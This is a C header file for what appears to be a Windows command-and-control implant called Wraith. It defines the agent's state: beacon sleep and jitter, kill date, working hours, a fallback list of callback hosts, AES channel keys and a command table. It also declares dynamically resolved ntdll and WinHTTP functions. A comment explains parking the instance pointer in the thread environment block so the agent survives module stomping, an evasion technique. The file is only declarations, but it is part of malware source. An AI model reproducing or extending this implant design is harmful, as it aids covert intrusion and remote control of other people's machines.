#ifndef WRAITH_H
#define WRAITH_H

#define WIN32_LEAN_AND_MEAN

#include <windows.h>
#include <winhttp.h>
#include <iphlpapi.h>
#include <lm.h>

#include <common/Defines.h>
#include <common/Macros.h>
#include <common/Native.h>

#include <core/MiniStd.h>
#include <core/Win32.h>
#include <core/Parser.h>
#include <core/Package.h>
#include <core/Command.h>
#include <core/Transport.h>
#include <core/TransportHttp.h>

#include <crypt/AesCrypt.h>

#define WIN_FUNC(x) __typeof__(x) * x;

typedef struct _HOST_DATA
{
    LPWSTR  Host;
    DWORD   Port;
    BOOL    Dead;
    DWORD   Failures;
    struct  _HOST_DATA* Next;
} HOST_DATA, *PHOST_DATA;

typedef struct _INSTANCE
{
    PTEB    Teb;

    struct {
        PVOID  ModuleBase;
        DWORD  ModuleSize;
        DWORD  AgentID;
        BOOL   Connected;
        DWORD  PID;
        DWORD  TID;
        DWORD  PPID;
        DWORD  OS_Arch;
    } Session;

    struct {
        /* sleep delay */
        DWORD  Sleeping;
        DWORD  Jitter;

        struct {
            UINT64     KillDate;
            UINT32     WorkingHours;

            PHOST_DATA Host;    /* current host */
            PHOST_DATA Hosts;   /* host linked list */
            UINT32     NumHosts;
            DWORD      Secure;
            LPWSTR     UserAgent;
            LPWSTR*    Uris;
            LPWSTR*    Headers;

            struct {
                BOOL   Enabled;
                LPWSTR  Url;
            } Proxy;
        } Transport;

        /* communication AES keys */
        struct {
            PBYTE  Key;
            PBYTE  IV;
        } AES;

    } Config;

    HANDLE  hHttpSession;

    PPACKAGE MetaData;
    PPACKAGE Packages;
    UINT32    CurrentRequestID;

    struct {
        /* ntdll.dll — those are not in the mingw headers so they get
         * declared by hand instead of through WIN_FUNC */
        NTSTATUS ( *LdrLoadDll ) ( PCWSTR, ULONG, PUNICODE_STRING, PVOID * );
        NTSTATUS ( *LdrGetProcedureAddress ) ( PVOID, PANSI_STRING, ULONG, PVOID * );
        PVOID    ( *RtlAllocateHeap ) ( HANDLE, DWORD, SIZE_T );
        PVOID    ( *RtlFreeHeap ) ( HANDLE, DWORD, PVOID );
        ULONG    ( *RtlRandomEx ) ( PULONG );
        NTSTATUS ( *RtlGetVersion ) ( PVOID );
        VOID     ( *RtlExitUserThread ) ( DWORD );
        VOID     ( *RtlExitUserProcess ) ( DWORD );
        NTSTATUS ( *NtQueryInformationProcess ) ( HANDLE, INT, PVOID, DWORD, PDWORD );

        /* kernel32 */
        WIN_FUNC( LocalAlloc )
        WIN_FUNC( LocalReAlloc )
        WIN_FUNC( LocalFree )
        WIN_FUNC( GetComputerNameExA )
        WIN_FUNC( CreateThread )
        WIN_FUNC( CloseHandle )
        WIN_FUNC( WaitForSingleObjectEx )
        WIN_FUNC( GetLocalTime )
        WIN_FUNC( GetSystemTimeAsFileTime )

        /* advapi32 */
        WIN_FUNC( GetUserNameA )
        WIN_FUNC( OpenProcessToken )
        WIN_FUNC( GetTokenInformation )

        /* iphlpapi */
        WIN_FUNC( GetAdaptersInfo )

        /* winhttp */
        WIN_FUNC( WinHttpOpen )
        WIN_FUNC( WinHttpConnect )
        WIN_FUNC( WinHttpOpenRequest )
        WIN_FUNC( WinHttpSetOption )
        WIN_FUNC( WinHttpAddRequestHeaders )
        WIN_FUNC( WinHttpSendRequest )
        WIN_FUNC( WinHttpReceiveResponse )
        WIN_FUNC( WinHttpReadData )
        WIN_FUNC( WinHttpQueryHeaders )
        WIN_FUNC( WinHttpCloseHandle )
    } Win32;

    struct {
        PVOID  Ntdll;
        PVOID  Kernel32;
        PVOID  Advapi32;
        PVOID  Iphlpapi;
        PVOID  WinHttp;
    } Modules;

    /* the command table. see Command.h for why this is not a static */
    COMMAND_ENTRY Commands[ WRAITH_COMMAND_MAX ];

} INSTANCE, *PINSTANCE;

/* the instance pointer is reached through the teb on purpose. a plain
 * extern makes mingw route every access through a .refptr slot which
 * needs a base relocation at load time, and a static parked in the
 * image would need a writable image which a module stomp can not give
 * us. ArbitraryUserPointer is documented application storage, thread
 * private, and the agent only ever runs on its own thread */
#define Instance ( *( ( PINSTANCE * ) ( ( PBYTE ) NtCurrentTeb() + 0x28 ) ) )

/* core */
VOID WraithMain( PVOID ModuleInst, PVOID Reserved );
VOID WraithInit( PVOID ModuleInst );
VOID WraithMetaData( PPACKAGE* MetaData, BOOL Header );
VOID WraithRoutine( );
DWORD WraithIsElevated( VOID );

/* config */
VOID WraithConfig( );

/* runtime */
VOID WraithSleep( VOID );
BOOL InWorkingHours( VOID );
BOOL ReachedKillDate( VOID );

#endif
